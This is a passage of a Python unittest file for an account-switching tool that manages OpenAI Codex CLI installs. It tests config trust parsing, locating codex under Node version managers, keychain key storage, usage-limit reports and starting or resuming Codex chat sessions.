                 ('single quotes', plain, f"[projects.'{proj}']\n{no}", False), ('double quotes', plain, f'[projects."{proj}"]\n{no}', False),
                 ('an inline table', plain, f'projects = {{"{proj}" = {{trust_level = "untrusted"}}}}\n', False),
                 ('a dotted key', plain, f'projects."{proj}".trust_level = "untrusted"\n', False),
                 ('spaces', plain, f'[ projects . "{proj}" ]\n{no}', False), ('no TOML', plain, '[projects\n', False),
                 ('an odd .git', lambda: (proj / '.git').write_text('what'), 'model = "x"\n', False)]
        for old in (False, True):  # a Python before 3.11 has no tomllib
            with mock.patch.dict(sys.modules, {'tomllib': None} if old else {}):
                for name, git, text, want in cases:
                    with self.subTest(name, old=old):
                        git()
                        conf.write_text(text)
                        self.assertIs(trusts(), want)
        plain()
        conf.unlink()
        self.assertTrue(trusts())
        conf.mkdir()
        self.assertFalse(trusts(), 'it is there and can not be read')

    @unittest.skipIf(os.name == 'nt', 'links need a permission there')
    def test_a_link_to_an_added_accounts_folder_is_that_account(self):
        self.add()
        home = self.chome('personal')
        (home / 'signed-in-marker').write_text('')
        self.own.symlink_to(home)
        self.sb.codex_default_look(NOW)
        self.assertEqual([a['id'] for a in self.sb.codex_accounts()], ['personal'])
        self.assertFalse(self.sb.codex_default_unseen())
        with self.assertRaises(ValueError):
            self.sb.account_add({'name': 'Default', 'agent': 'codex', 'id': 'codex-default'}, NOW)
        self.own.unlink()  # listed first, and linked after that
        self.used()
        self.sb.codex_default_look(NOW)
        self.assertEqual([a['id'] for a in self.sb.codex_accounts()], ['codex-default', 'personal'])
        self.own.rename(self.home / 'was')
        self.own.symlink_to(home)
        self.assertEqual([a['id'] for a in self.sb.codex_accounts()], ['personal'])

    def test_check_again_asks_after_it_was_removed_and_leaves_it_off(self):
        self.used()
        self.sb.codex_default_look(NOW)
        self.sb.account_remove({'account': 'codex-default'}, NOW)
        ask = lambda: self.sb.rpc({'verb': 'accounts', 'agent': 'codex', 'refresh': True}, NOW)['agent_setup']['codex'].get('signed_in')  # noqa: E731
        self.assertIs(ask(), True)
        (self.own / 'signed-in-marker').unlink()
        self.assertIs(ask(), False)
        self.assertEqual(self.sb.codex_accounts(), [])

    @unittest.skipIf(os.name == 'nt', 'Codex chats run on macOS and Linux')
    def test_installing_and_uninstalling_switchboard_leaves_it_alone(self):
        self.used()
        self.sb.codex_default_look(NOW)
        (self.own / 'hooks.json').write_text(json.dumps({'hooks': {'Stop': [{'hooks': [{'type': 'command', 'command': 'echo mine'}]}]}}))
        before = self.files()
        self.add()
        self.sb.install(home=self.home)
        self.assertIn('codex-hook', (self.chome('personal') / 'hooks.json').read_text())
        self.assertEqual(self.files(), before)
        self.sb.uninstall(home=self.home)
        self.assertNotIn('codex-hook', (self.home / '.codex-personal' / 'hooks.json').read_text())
        self.assertEqual(self.files(), before)


class FindCodexTest(CodexBase):
    """codex installed with npm under a Node version manager is found though a background PATH never has it (a Mac
    with Codex under nvm showed "Codex is not installed")."""

    def setUp(self):
        super().setUp()
        self.saved_mgr = {k: os.environ.get(k) for k in ('NVM_DIR', 'FNM_DIR', 'N_PREFIX')}
        for k in self.saved_mgr:
            os.environ.pop(k, None)

    def tearDown(self):
        for k, v in self.saved_mgr.items():
            os.environ.pop(k, None)
            if v is not None:
                os.environ[k] = v
        super().tearDown()

    def put(self, rel):
        p = self.home / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text('#!/bin/sh\n')
        p.chmod(0o755)
        return p

    def test_nvm_newest_node_first(self):
        (self.home / '.nvm/versions/node/v20.5.0/bin').mkdir(parents=True)  # a version without codex
        old = self.put('.nvm/versions/node/v9.11.2/bin/codex')
        new = self.put('.nvm/versions/node/v24.19.0/bin/codex')
        self.assertEqual(self.sb._codex_node_installs(self.home), [new, old])

    def test_nvm_dir_fnm_and_mise(self):
        os.environ['NVM_DIR'] = str(self.tmp / 'nvm')
        a = self.tmp / 'nvm/versions/node/v22.1.0/bin/codex'
        a.parent.mkdir(parents=True)
        a.write_text('')
        b = self.put('.local/share/fnm/node-versions/v23.0.0/installation/bin/codex')
        c = self.put('.local/share/mise/installs/node/21.7.1/bin/codex')
        self.assertEqual(self.sb._codex_node_installs(self.home), [a, b, c])

    @unittest.skipIf(os.name == 'nt', 'looks for the names npm gives it on macOS and Linux')
    def test_found_without_path_and_its_node_goes_first(self):
        exe = self.put('.nvm/versions/node/v24.19.0/bin/codex')
        os.environ.pop('SB_CODEX_EXE')
        saved = os.environ.get('PATH')
        os.environ['PATH'] = str(self.tmp / 'empty')
        try:
            if any(Path(p).is_file() for p in ('/opt/homebrew/bin/codex', '/usr/local/bin/codex')):
                self.skipTest('this computer has a codex in a fixed place, which is found first')
            self.assertEqual(self.sb.codex_exe(), str(exe))
            env = self.sb.codex_env_home(None)
            self.assertEqual(env['PATH'].split(os.pathsep)[0], str(exe.parent))
            a = self.add('Work')
            self.assertTrue(self.sb.codex_wire_extra(self.sb.any_account(a['id']), {})['installed'])
        finally:
            os.environ['PATH'] = saved

    @unittest.skipIf(os.name == 'nt', 'shell scripts')
    def test_an_install_that_does_not_run_is_passed_over(self):
        if any(Path(p).is_file() for p in ('/opt/homebrew/bin/codex', '/usr/local/bin/codex')):
            self.skipTest('this computer has a codex in a fixed place, which is tried first')
        broken = self.put('.nvm/versions/node/v24.19.0/bin/codex')  # its node was removed: env: node: No such file
        broken.write_text('#!/bin/sh\necho "env: node: No such file or directory" >&2\nexit 127\n')
        good = self.put('.nvm/versions/node/v22.22.3/bin/codex')
        good.write_text('#!/bin/sh\necho codex-cli 0.179.0\n')
        os.environ.pop('SB_CODEX_EXE')
        saved = os.environ.get('PATH')
        os.environ['PATH'] = '/usr/bin:/bin'
        try:
            self.assertEqual(self.sb.codex_exe(), str(good))
            self.assertEqual(self.sb.codex_version(), '0.179.0')
            self.sb._CODEX_PROBE.clear()  # a new process: the answer comes from the file, nothing is run again
            broken.write_text('#!/bin/sh\nexit 127\n')
            os.utime(broken, (1, 1))
            self.assertEqual(self.sb.codex_exe(), str(good))
        finally:
            os.environ['PATH'] = saved

    def test_not_installed_error_goes_once_installed(self):
        a = self.add('Work')
        codex, os.environ['SB_CODEX_EXE'] = os.environ['SB_CODEX_EXE'], str(self.tmp / 'nope')

        def missing():
            raise ValueError(self.sb.CODEX_MISSING)
        self.sb.refresh_account(NOW, asker=missing, account=a['id'])  # tried while Codex was missing
        self.assertEqual(self.sb.account_view(a['id'])['error'], self.sb.CODEX_MISSING)
        os.environ['SB_CODEX_EXE'] = codex  # now installed
        wire = {'usage': self.sb.account_view(a['id'])}
        extra = self.sb.codex_wire_extra(self.sb.any_account(a['id']), wire)
        self.assertTrue(extra['installed'])
        self.assertIsNone(extra['usage']['error'])
        self.assertIsNone(self.sb.account_view(a['id']))  # the kept failure is gone, and the next poll asks again
        self.assertTrue(self.sb.account_due(NOW + 1, 60, a['id']))


class SecretsTest(CodexBase):
    def test_a_key_lives_in_the_keychain_and_only_reaches_its_own_codex(self):
        self.add(auth='api_key')
        self.sb.rpc_accounts('account_key', {'verb': 'account_key', 'account': 'personal', 'key': SECRET}, NOW, lambda: [])
        self.assertEqual(self.keys.d, {'account-personal/OPENAI_API_KEY': SECRET})
        os.environ['OPENAI_API_KEY'] = 'sk-from-the-shell'
        os.environ['CLAUDE_CONFIG_DIR'] = '/elsewhere'
        env = self.sb.codex_env('personal')
        self.assertEqual(env['OPENAI_API_KEY'], SECRET)
        self.assertEqual(env['CODEX_HOME'], str(self.chome('personal')))
        self.assertNotIn('CLAUDE_CONFIG_DIR', env)
        self.assertNotIn('OPENAI_API_KEY', self.sb.codex_env('personal', with_key=False))
        self.assertNotIn('OPENAI_API_KEY', self.sb.codex_env_home(self.chome('personal')))
        files = ' '.join(p.read_text(errors='ignore') for p in (self.tmp / 'sbhome').rglob('*') if p.is_file())
        files += ' '.join(p.read_text(errors='ignore') for p in self.chome('personal').rglob('*') if p.is_file())
        self.assertNotIn(SECRET, files)
        w = self.sb.account_wire(self.sb.any_account('personal'), NOW)
        self.assertEqual((w['has_key'], w['signed_in'], w['method']), (True, True, 'api_key'))
        self.assertNotIn(SECRET, json.dumps(w))

    def test_the_sign_in_file_is_never_opened(self):
        self.add()
        h = self.chome('personal')
        (h / 'auth.json').write_text(json.dumps({'tokens': {'refresh_token': AUTH_SECRET}}))
        (h / 'signed-in-marker').write_text('')
        _opened.clear()
        st = self.sb.account_status('personal', NOW, fresh=True)
        self.assertEqual(st, {'signed_in': True, 'method': 'chatgpt'})
        FakeServer.answers.update({'account/read': ACCT_CHATGPT, 'account/rateLimits/read': RL_PLUS})
        self.sb.refresh_account(NOW, account='personal')
        self.sb.accounts_wire(NOW)
        self.sb.codex_rows(NOW, alive=set())
        self.sb.codex_install_home(h)
        self.assertFalse([p for p in _opened if p.endswith('auth.json')])
        dump = ' '.join(p.read_text(errors='ignore') for p in (self.tmp / 'sbhome').rglob('*') if p.is_file())
        self.assertNotIn(AUTH_SECRET, dump)
        self.assertNotIn('someone@example.com', dump)  # the account's email is never kept
        self.assertNotIn('Logged in using', dump)  # nor the line `codex login status` printed

    def test_signed_out_says_so(self):
        self.add()
        self.assertEqual(self.sb.account_status('personal', NOW, fresh=True), {'signed_in': False, 'method': None})

    def test_login_runs_codex_login_in_that_accounts_home(self):
        self.add()
        r = self.sb.account_login({'account': 'personal'}, NOW, 'login')
        d = self.sb.login_take(r['token'], NOW)
        self.assertEqual(self.sb.login_argv(d, exe='codex'), ['codex', 'login'])
        r = self.sb.account_login({'account': 'personal', 'method': 'device'}, NOW, 'login')
        self.assertEqual(self.sb.login_argv(self.sb.login_take(r['token'], NOW), exe='codex'), ['codex', 'login', '--device-auth'])
        r = self.sb.account_login({'account': 'personal'}, NOW, 'logout')
        self.assertEqual(self.sb.login_argv(self.sb.login_take(r['token'], NOW), exe='codex'), ['codex', 'logout'])
        with self.assertRaises(ValueError):
            self.sb.account_login({'account': 'personal', 'method': 'console'}, NOW, 'login')
        self.sb.account_set({'account': 'personal', 'auth': 'api_key'}, NOW)
        with self.assertRaises(ValueError):  # a key account saves its key instead
            self.sb.account_login({'account': 'personal'}, NOW, 'login')

    def test_the_login_terminal_gets_that_accounts_codex_home(self):
        self.add()
        import time
        tok = self.sb.account_login({'account': 'personal'}, time.time(), 'login')['token']
        got = {}
        rc = self.sb.run_term(f'term {tok}', isatty=lambda: True,
                              execve=lambda exe, argv, env: got.update(argv=argv, env=env),
                              run=lambda argv, env, cwd: got.update(argv=argv, env=env) or subprocess.CompletedProcess(argv, 0))  # Windows
        self.assertEqual(rc, 0)
        self.assertEqual(got['argv'][1:], ['login'])
        self.assertEqual(got['env']['CODEX_HOME'], str(self.chome('personal')))
        self.assertNotIn('CLAUDE_CONFIG_DIR', got['env'])


class UsageTest(CodexBase):
    def test_a_plus_plan_report(self):
        rep = self.sb.codex_report({'account': ACCT_CHATGPT, 'rate': RL_PLUS}, NOW)
        self.assertEqual(rep['plan'], 'plus')
        rows = {(r['kind'], r['label']): r for r in rep['limits']}
        self.assertEqual(rows[('session', None)]['pct'], 12)
        self.assertEqual(rows[('session', None)]['reset'], self.sb._acct_time(NOW + 3600))
        self.assertEqual(rows[('weekly_all', None)]['pct'], 40)
        self.assertEqual(rows[('weekly_scoped', 'GPT-5.5-Codex-Spark')]['pct'], 7)
        self.assertEqual(rep['credits'], {'has': True, 'unlimited': False, 'balance': '12.5'})
        self.assertNotIn('no_session', rep)
        self.assertNotIn('someone@example.com', json.dumps(rep))
        lim = self.sb.account_limits(rep)
        self.assertEqual((lim['five_hour'], lim['seven_day']), (12, 40))

    def test_a_plan_without_the_five_hour_window(self):
        rep = self.sb.codex_report({'account': ACCT_CHATGPT, 'rate': RL_WEEK_ONLY}, NOW)
        self.assertTrue(rep['no_session'])
        self.assertEqual([r['kind'] for r in rep['limits']], ['weekly_all'])

    def test_signed_out_and_key_accounts(self):
        with self.assertRaises(RuntimeError):
            self.sb.codex_report({'account': ACCT_NONE, 'rate': {'error': 'codex account authentication required to read rate limits'}}, NOW)
        rep = self.sb.codex_report({'account': {'account': {'type': 'apiKey'}, 'requiresOpenaiAuth': True},
                                    'rate': {'error': 'no limits'}}, NOW)
        self.assertEqual((rep['plan'], rep['available'], rep['limits']), ('api_key', False, []))

    def test_refresh_keeps_the_report_and_the_account_shows_it(self):
        self.add()
        FakeServer.answers.update({'account/read': ACCT_WEEK, 'account/rateLimits/read': RL_WEEK_ONLY})
        self.sb.refresh_account(NOW, account='personal')
        w = self.sb.account_wire(self.sb.any_account('personal'), NOW)
        self.assertEqual(w['usage']['limits'][0]['kind'], 'weekly_all')
        self.assertEqual(w['limits']['seven_day'], 55)
        self.assertIsNone(w['limits']['five_hour'])
        self.assertTrue(w['limits']['no_five_hour'])
        self.assertTrue(w['no_five_hour'])
        methods = [m for _, m, _ in FakeServer.calls]
        self.assertIn('account/rateLimits/read', methods)

    def test_a_signed_out_refresh_says_so(self):
        self.add()
        FakeServer.answers.update({'account/read': ACCT_NONE,
                                   'account/rateLimits/read': self.sb.CodexRpcError({'code': -32600, 'message': 'codex account authentication required to read rate limits'})})
        c = self.sb.refresh_account(NOW, account='personal')
        self.assertEqual(c['error'], 'Not signed in.')

    def test_a_replys_limits_join_the_account(self):
        self.add()
        rl = {'limit_id': 'codex', 'primary': {'used_percent': 12.5, 'window_minutes': 300, 'resets_at': NOW + 3600},
              'secondary': {'used_percent': 40.0, 'window_minutes': 10080, 'resets_at': NOW + 86400}, 'plan_type': None}
        self.sb.codex_sighting_put('personal', rl, NOW)
        lim = self.sb.latest_limits(NOW, 'personal')
        self.assertEqual((lim['five_hour'], lim['seven_day']), (12.5, 40.0))
        self.assertNotIn('no_five_hour', lim)
        self.assertIsNone(self.sb.latest_limits(NOW, 'default'))  # never another account's
        other = dict(rl, limit_id='codex_other')
        self.assertIsNone(self.sb.codex_sighting_put('personal', other, NOW))  # another limit is not the plan's

    def test_the_list_asks_each_codex_account_in_turn(self):
        self.add()
        spawned = []
        self.sb.spawn_account_refresh = lambda now, aid=None: spawned.append(aid)
        self.sb.claude_agents = lambda: []
        self.sb.tend_launcher = lambda: None
        self.sb.codex_alive = lambda runner=None: set()
        r = self.sb.rpc({'verb': 'list', 'usage_by': {'personal': 60}, 'budgets': {'personal': {'blocking': True}}}, NOW, agents=[])
        self.assertTrue(r['ok'])
        self.assertEqual(spawned, ['personal'])
        self.assertIn('codex', r['features'])
        self.assertEqual(r['versions']['codex'], '0.178.0')

    def test_the_usage_verb_answers_for_a_codex_account(self):
        self.add()
        FakeServer.answers.update({'account/read': ACCT_CHATGPT, 'account/rateLimits/read': RL_PLUS})
        r = self.sb.rpc({'verb': 'account_usage', 'account': 'personal', 'max_age': 0}, NOW, agents=[])
        self.assertTrue(r['ok'])
        self.assertEqual((r['account']['plan'], r['account_id'], r['limits']['five_hour']), ('plus', 'personal', 12))


ACCT_WEEK = {'account': {'type': 'chatgpt', 'email': 'someone@example.com', 'planType': 'free'}, 'requiresOpenaiAuth': True}


def rollout(path, sid, cwd, prompt='Fix the tests', rl=None, done=True, model='gpt-5.5-codex', effort='high'):
    """A rollout in the format Codex 0.178.0 writes (seen on a signed-out run against a local stand-in server)."""
    lines = [{'timestamp': '2026-12-17T01:39:32.109Z', 'type': 'session_meta',
              'payload': {'id': sid, 'session_id': sid, 'cwd': cwd, 'timestamp': '2026-12-17T01:39:32.109Z', 'cli_version': '0.178.0',
                          'source': 'cli', 'model_provider': 'openai', 'originator': 'codex-tui'}},
             {'timestamp': '2026-12-17T01:39:32.193Z', 'type': 'event_msg', 'payload': {'type': 'task_started', 'turn_id': 't1'}},
             {'timestamp': '2026-12-17T01:39:32.200Z', 'type': 'event_msg', 'payload': {'type': 'user_message', 'message': prompt}},
             {'timestamp': '2026-12-17T01:39:32.232Z', 'type': 'turn_context',
              'payload': {'turn_id': 't1', 'cwd': cwd, 'approval_policy': 'on-request', 'model': model, 'effort': effort}},
             {'timestamp': '2026-12-17T01:39:32.343Z', 'type': 'event_msg',
              'payload': {'type': 'token_count', 'info': {'total_token_usage': {'total_tokens': 15},
                                                          'last_token_usage': {'input_tokens': 9000, 'total_tokens': 9100},
                                                          'model_context_window': 258400},
                          'rate_limits': rl}}]
    if done:
        lines.append({'timestamp': '2026-12-17T01:39:32.393Z', 'type': 'event_msg', 'payload': {'type': 'task_complete', 'turn_id': 't1'}})
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text('\n'.join(json.dumps(x) for x in lines) + '\n')
    return str(path)


class ChatsTest(CodexBase):
    def setUp(self):
        super().setUp()
        # The process numbers here are made up. A real program with the same number must not be taken for one of them.
        self.sb._proc_start = lambda pid: None

    def test_windows_console_keeps_a_split_surrogate_pair(self):
        text = 'a\U0001f680b'
        raw = text.encode('utf-16-le')
        self.assertEqual(b''.join(self.sb._win_console_input([raw[:4], raw[4:]])), text.encode('utf-8'))

    def test_stopped_transcript_uses_list_index_and_rejects_uncertain_runs(self):
        sb, run = self.sb, 'a' * 20
        tp = sb.codex_state() / 'sample.jsonl'
        tp.write_text('hello')
        end = tp.stat().st_mtime + 1
        sb._jput(sb._codex_run_path(run), dict(run=run, sid=SID_X, status='stopped', ended=end - 20, stopped_at=end))
        sb.codex_rows(end, alive={})
        with mock.patch.object(sb, 'codex_runs', side_effect=AssertionError):
            self.assertTrue(sb._codex_gone(SID_X, tp))
            with mock.patch.object(sb, '_codex_ext_path') as ext:
                ext.return_value.lstat.side_effect = PermissionError()
                self.assertFalse(sb._codex_gone(SID_X, tp))
                ext.return_value.lstat.side_effect = None
                self.assertFalse(sb._codex_gone(SID_X, tp))
            os.utime(tp, (end + 5, end + 5))
            self.assertFalse(sb._codex_gone(SID_X, tp))
            os.utime(tp, (end - 1, end - 1))
            sb._codex_run_path(run).write_text('{')
            self.assertFalse(sb._codex_gone(SID_X, tp))

    def test_windows_start_open_stop_resume(self):
        self.add()
        sb, live, launched = self.sb, set(), []
        sb.IS_WIN = True
        sb._win_codex_check = lambda: None
        sb.need_signed_in = lambda *a, **kw: None
        sb.codex_signed_out = lambda *a: False
        sb.codex_tmux = lambda *a: self.fail('Windows must not use tmux')

        def launch(run, cmd):
            self.assertEqual(cmd, 'codex-host')
            live.add(run)
            launched.append(run)
            sb.codex_run_update(run, {'win_ready': True, 'status': 'idle', 'sid': SID_X})

        def active(run, stop=False):
            if stop:
                live.remove(run)
            return run in live

        sb.acp_spawn = launch
        sb._win_codex_active = active
        req = dict(folder='proj', account='personal', agent='codex', prompt='Check')
        self.assertTrue(sb.codex_start(req, NOW, wait_sid=0)['ok'])
        run, = launched
        rec = sb.codex_run_get(run)
        self.assertEqual(sb.codex_alive(), {run})
        with mock.patch.object(sb, '_win_codex_attach', return_value=0) as attach:
            self.assertEqual(sb.run_term('term ' + run, isatty=lambda: True), 0)
            attach.assert_called_once_with(rec)
        sb.rpc_codex('resume', {}, NOW, rec, runner=self.run)
        self.assertEqual(launched, [run])
        live.add('another')
        sb.rpc_codex('stop', {}, NOW, rec)
        self.assertEqual(live, {'another'})
        sb.rpc_codex('resume', {}, NOW + 1, sb.codex_run_get(run), runner=self.run)
        self.assertEqual(len(launched), 2)
        resumed = sb.codex_run_get(launched[-1])
        self.assertEqual((resumed['resume'], resumed['cwd'], resumed['account']), (SID_X, rec['cwd'], 'personal'))

    def test_codex_terminal_started_but_died_before_message_receipt(self):
        sb = self.sb
        def launch(run, cmd):
            sb.codex_run_update(run, dict(win_ready=True, up=True, codex_pid=22, ended=NOW + 1, rc=1))
        with mock.patch.object(sb, '_codex_launch_check'), mock.patch.object(sb, 'IS_WIN', True), \
                mock.patch.object(sb, 'acp_spawn', side_effect=launch):
            ticket = sb.codex_launch(dict(resume=SID_X, account='personal', cwd=str(self.tmp), prompt='Next'), NOW)
        req = dict(id=ticket['job'])
        run = sb.codex_runs()[0]['run']
        for pending in (False, True):
            if pending:
                sb._jput(sb.paths_q()['queue'] / (ticket['job'] + '.result.json'),
                         dict(state='running', pending_codex=run, started=NOW))
            sb.codex_run_update(run, {'prompt_at': None})
            result = sb.rpc_jobs('job', req, NOW + 2, lambda: [])
            self.assertEqual(result['state'], 'error')
            self.assertTrue(result['unclear'])
            sb.codex_run_update(run, {'prompt_at': NOW})
            self.assertEqual(sb.rpc_jobs('job', req, NOW + 2, lambda: [])['state'], 'done')

    def test_windows_unknown_does_not_stop_or_resume(self):
        sb = self.sb
        sb.IS_WIN = True
        rec = {'run': 'ab' * 10, 'win_ready': True, 'sid': SID_X}
        sb._jput(sb._codex_run_path(rec['run']), rec)
        sb._win_codex_active = lambda run: None
        for verb in ('stop', 'resume', 'dismiss'):
            with self.assertRaisesRegex(sb.RpcError, 'Windows terminal'):
                sb.rpc_codex(verb, {}, NOW, rec)

    def test_windows_reconnect_replays_before_live_bytes(self):
        screen = self.sb._WinCodexScreen()
        screen.put(b'first')
        for n in range(2):
            done, got = threading.Event(), []

            class Viewer:
                def send_bytes(self, data):
                    got.append(data)
                    if len(got) == 1:
                        screen.put(b' next')
                    else:
                        done.set()

            screen.follow(Viewer(), done)
            self.assertEqual(got, [b'first' + b' next' * n, b' next'])

    def start(self, signed_in=True, **kw):
        if self.sb.IS_WIN:
            self.skipTest('Codex chats run on macOS and Linux')
        self.sb.codex_alive = lambda runner=None: self.run.alive
        for a in self.sb.codex_accounts() if signed_in else ():
            (Path(a['home']) / 'signed-in-marker').write_text('')
        req = dict({'verb': 'start', 'agent': 'codex', 'folder': 'proj', 'prompt': 'Fix the tests'}, **kw)
        return self.sb.codex_start(req, NOW, runner=self.run, trust=lambda home, folder: None, wait_sid=0)

    def test_a_signed_out_account_is_asked_to_sign_in_first(self):
        self.add()
        with self.assertRaises(ValueError) as e:
            self.start(signed_in=False)
        self.assertIn("isn't signed in", str(e.exception))
        self.assertEqual(self.run.calls, [])  # no tmux, no Codex login screen in a background terminal
        (self.chome('personal') / 'signed-in-marker').write_text('')  # signed in since: the kept "no" is asked again
        self.assertTrue(self.start(signed_in=False)['ok'])

    def test_master_without_worker_tools_never_starts_a_regular_chat(self):
        self.add()
        self.start()
        run = self.sb.codex_runs()[0]['run']
        self.sb.codex_run_update(run, {'master_job': True})
        proc = mock.Mock()
        with mock.patch.object(self.sb, 'codex_accepts_tools', return_value=False):
            self.assertEqual(self.sb.codex_run_main(run, io.StringIO(), proc), 1)
            # Detached console (e.g. pythonw.exe on Windows where sys.stdout is None) must not crash.
            with mock.patch.object(self.sb.sys, 'stdout', None):
                self.assertEqual(self.sb.codex_run_main(run, None, proc), 1)
        proc.assert_not_called()
        self.assertEqual(self.sb.codex_run_get(run)['status'], 'stopped')

    def test_an_old_codex_gets_one_launch_without_the_settings(self):
        self.add()
        self.start()
        run = self.sb.codex_runs()[0]['run']
        proc = mock.Mock(return_value=mock.Mock(returncode=0))
        with mock.patch.object(self.sb, 'codex_accepts_tools', return_value=False):
            self.sb.codex_run_main(run, io.StringIO(), proc)
        self.assertEqual(proc.call_count, 1)
        self.assertNotIn('mcp_servers.switchboard', ' '.join(proc.call_args.args[0]))
        self.assertTrue(self.sb.codex_run_get(run)['tools_missing'])

    def test_a_refused_model_reopens_without_sending_anything(self):
        self.add()
        self.start()
        run = self.sb.codex_runs()[0]['run']
        for text, count in [('', 2), ('keep  this\n  indentation', 1)]:
            self.sb.codex_run_update(run, {'resume': SID_X, 'sid': SID_X, 'prompt': text, 'opts': {'model': 'wrong'},
                                           'previous_opts': {'model': 'earlier'}})
            proc = mock.Mock(side_effect=[mock.Mock(returncode=2), mock.Mock(returncode=0)])
            with mock.patch.object(self.sb, 'codex_accepts_tools', return_value=True), mock.patch.object(self.sb, 'codex_refusal', return_value='No.'):
                self.sb.codex_run_main(run, io.StringIO(), proc)
            self.assertEqual(proc.call_count, count)
            if text:
                self.assertEqual(proc.call_args.args[0][-1], text)
            else:
                self.assertEqual(self.sb.codex_run_get(run)['opts'], {'model': 'earlier'})
                self.assertEqual(proc.call_args.args[0][-1], SID_X)

    def test_chrome_requested_but_bridge_missing_is_reported(self):
        self.add()
        self.start(codex={'chrome': True})
        run = self.sb.codex_runs()[0]['run']
        with mock.patch.object(self.sb, 'codex_chrome_flags', return_value=[]):
            self.sb.codex_run_main(run, io.StringIO(), mock.Mock(return_value=mock.Mock(returncode=0)))
        self.assertTrue(self.sb.codex_run_get(run)['chrome_missing'])

    def test_a_changed_model_or_conflicting_approval_leaves_codex_running(self):
        run, _, _ = self.chat(bypass=True)
        rec = self.sb.codex_find(SID_X)
        self.sb.codex_models_put('personal', [{'id': 'gpt-6', 'efforts': ['low']}])
        rec['opts'] = {'model': 'removed', 'bypass': True}
        for opts, why in [({'effort': 'low'}, 'model'), ({'approval': 'on-request'}, 'bypasses')]:
            with self.assertRaisesRegex(ValueError, why):
                self.sb.rpc_codex('resume', {'relaunch': True, 'codex': opts}, NOW, rec, runner=self.run)
            self.assertEqual(self.run.alive, {run})

    def test_approval_restart_keeps_the_last_turn_and_restores_on_refusal(self):
        run, _, write = self.chat(chrome=True, approval='on-request')
        write(2, 'turn_context', model='gpt-6', effort='medium', sandbox_policy={'type': 'read-only'})
        rec = self.sb.codex_find(SID_X)
        with mock.patch.object(self.sb, 'codex_status_now', return_value='idle'), \
                mock.patch.object(self.sb, 'need_signed_in'), mock.patch.object(self.sb, 'codex_stop_run', return_value=True) as stop, \
                mock.patch.object(self.sb, 'codex_launch') as launch:
            with self.assertRaisesRegex(ValueError, 'workspace-write'):
                self.sb.rpc_codex('resume', {'relaunch': True, 'codex': {'approval': 'auto'}}, NOW, rec, runner=self.run)
            stop.assert_not_called()
            self.sb.rpc_codex('resume', {'relaunch': True, 'codex': {'approval': 'never'}}, NOW, rec, runner=self.run)
            restart = launch.call_args.args[0]
        self.assertEqual((restart['resume'], restart['cwd'], restart['account'], restart['prompt']),
                         (SID_X, rec['cwd'], rec['account'], ''))
        self.assertEqual(restart['transcript'], rec['transcript'])
        expected = dict(model='gpt-6', effort='medium', sandbox='read-only', chrome=True)
        self.assertEqual(restart['opts'], dict(expected, approval='never'))
        self.assertEqual(restart['previous_opts'], dict(expected, approval='on-request'))
        self.sb.codex_run_update(run, dict(restart, up=False, first_sid=None, codex_pid=None))
        proc = mock.Mock(side_effect=[mock.Mock(returncode=1), mock.Mock(returncode=0)])
        with mock.patch.object(self.sb, 'codex_accepts_tools', return_value=True), mock.patch.object(self.sb, 'codex_refusal', return_value='No.'):
            self.sb.codex_run_main(run, io.StringIO(), proc)
        self.assertEqual(proc.call_count, 2)
        self.assertEqual(proc.call_args.args[0][-1], SID_X)
        self.assertIn('on-request', proc.call_args.args[0])

    def test_a_late_question_prevents_an_approval_restart(self):
        run, _, _ = self.chat()
        rec = self.sb.codex_find(SID_X)
        with mock.patch.object(self.sb, 'codex_status_now', return_value='waiting'):
            with self.assertRaisesRegex(ValueError, 'no longer idle'):
                self.sb.rpc_codex('resume', {'relaunch': True, 'codex': {'approval': 'never'}}, NOW, rec, runner=self.run)
        self.assertEqual(self.run.alive, {run})

    def test_a_missing_effort_does_not_stop_codex(self):
        run, _, _ = self.chat()
        self.sb.codex_models_put('personal', [{'id': 'gpt-6', 'efforts': ['low']}])
        with self.assertRaisesRegex(ValueError, 'effort'):
            self.sb.rpc_codex('resume', {'relaunch': True, 'model': 'gpt-6', 'effort': 'high'}, NOW,
                              self.sb.codex_find(SID_X), runner=self.run)
        self.assertEqual(self.run.alive, {run})

    def test_a_model_change_marks_the_chat_once(self):
        rows = [(i, json.dumps({'type': 'turn_context', 'payload': {'model': m}}).encode())
                for i, m in enumerate(['one', 'one', 'two', 'two'])]
        self.assertEqual([it['text'] for it in self.sb.codex_items(rows)], ['Now using two.'])
        rows = [(i, json.dumps({'type': 'assistant', 'message': {'model': m, 'content': [{'type': 'text', 'text': 'hello'}]}}).encode())
                for i, m in enumerate(['one', 'two', 'two'])]
        self.assertEqual([it['text'] for it in self.sb.chat_items(rows) if it['k'] == 'note'], ['Model changed to two.'])

    def test_a_restart_ends_the_running_chat_only_for_an_account_that_is_signed_in(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('UserPromptSubmit', run, prompt='x')
        for says, why in (({'signed_in': False}, "isn't signed in"), (None, "Couldn't check")):
            for kept in (True, False):
                self.sb._jput(self.sb.paths()['state'] / 'auth_status.personal.json', {'at': NOW, 'status': {'signed_in': kept}})
                self.sb.codex_status_ask = lambda aid, timeout=20: says
                with self.assertRaisesRegex(ValueError if says else self.sb.RpcError, why):
                    self.sb.rpc_codex('resume', {'sid': SID_X, 'relaunch': True}, NOW, self.sb.codex_find(SID_X), runner=self.run)
                self.assertEqual(self.run.alive, {run})

    def test_npm_wrapper_preserves_the_first_message(self):
        self.add()
        folder = self.tmp / 'npm'
        js = folder / 'node_modules' / '@openai' / 'codex' / 'bin' / 'codex.js'
        js.parent.mkdir(parents=True)
        js.touch()
        (folder / 'node.exe').touch()
        with mock.patch.object(self.sb, 'codex_exe', return_value=str(folder / 'codex.cmd')):
            r = self.start(prompt='Check this:\n\n    and  that')
        res = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())
        rec = self.sb.codex_run_get(res['bg_id'])
        self.assertEqual(rec['prompt'], 'Check this:\n\n    and  that')
        argv = self.sb.codex_argv(rec, str(folder / 'codex.cmd'))
        self.assertEqual(argv[:2], [str(folder / 'node.exe'), str(js)])
        self.assertEqual(argv.count(rec['prompt']), 1)

    @unittest.skipUnless(os.name == 'nt', 'Windows argument passing')
    def test_windows_wrapper_only_real_process_receives_one_literal_prompt(self):
        import shutil
        node = os.environ.get('SB_TRY_NODE') if os.environ.get('SB_TRIES_HOME') else shutil.which('node.exe')
        if not node:
